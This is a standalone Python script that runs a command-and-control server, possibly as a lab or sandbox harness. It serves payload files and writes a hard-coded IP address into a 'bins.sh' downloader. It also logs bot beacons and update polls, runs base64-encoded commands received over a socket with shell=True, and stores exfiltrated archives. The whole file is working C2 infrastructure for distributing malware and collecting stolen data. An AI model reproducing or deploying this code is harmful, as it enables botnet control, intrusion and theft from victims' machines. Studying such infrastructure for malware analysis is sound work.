#!/usr/bin/env python3
import base64, json, os, socketserver, subprocess, threading, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

OUT = Path("/out"); OUT.mkdir(exist_ok=True)
LOG = OUT / "c2.log"
PAY = Path("/payload")
LOCK = threading.Lock()

def rec(**kw):
    kw["t"] = time.time()
    with LOCK, LOG.open("a") as f:
        f.write(json.dumps(kw) + "\n")

class HTTP(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        name = self.path.rsplit("/", 1)[-1]
        f = PAY / name
        if not f.is_file():
            self.send_error(404); return
        data = f.read_bytes()
        if name == "bins.sh":
            data = data.replace(b"__C2__", os.environ.get("C2_IP", "92.119.165.74").encode())
        self.send_response(200)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers(); self.wfile.write(data)
        rec(ev="download", path=self.path, ua=self.headers.get("User-Agent"),
            src=self.client_address[0], n=len(data))

def serve_http():
    ThreadingHTTPServer(("0.0.0.0", 81), HTTP).serve_forever()

class Line(socketserver.StreamRequestHandler):
    def handle(self):
        peer = self.client_address[0]
        for raw in self.rfile:
            rec(ev="beacon", port=self.server.server_address[1], src=peer,
                body=raw.decode(errors="replace").strip()[:512])

class Shell(socketserver.StreamRequestHandler):
    def handle(self):
        peer = self.client_address[0]; rec(ev="shell-connect", src=peer)
        for raw in self.rfile:
            cmd = base64.b64decode(raw.strip()).decode(errors="replace")
            rec(ev="shell-cmd", src=peer, cmd=cmd)
            try:
                r = subprocess.run(cmd, shell=True, capture_output=True, timeout=20)
                out = r.stdout + r.stderr
            except subprocess.TimeoutExpired:
                out = b"timeout\n"
            self.wfile.write(base64.b64encode(out) + b"\n"); self.wfile.flush()

class Exfil(socketserver.StreamRequestHandler):
    def handle(self):
        peer = self.client_address[0]
        n = int.from_bytes(self.rfile.read(8), "big")
        data = self.rfile.read(n)
        (OUT / f"exfil-{int(time.time())}.tgz").write_bytes(data)
        rec(ev="exfil", src=peer, n=n)

class Update(socketserver.StreamRequestHandler):
    def handle(self):
        for raw in self.rfile:
            rec(ev="update-poll", src=self.client_address[0],
                body=raw.decode(errors="replace").strip()[:256])

def threaded(port, handler):
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    socketserver.ThreadingTCPServer(("0.0.0.0", port), handler).serve_forever()

if __name__ == "__main__":
    threading.Thread(target=serve_http, daemon=True).start()
    for p, h in ((3778, Line), (5001, Shell), (5002, Update), (9999, Exfil)):
        threading.Thread(target=threaded, args=(p, h), daemon=True).start()
    rec(ev="c2-up")
    while True: time.sleep(3600)
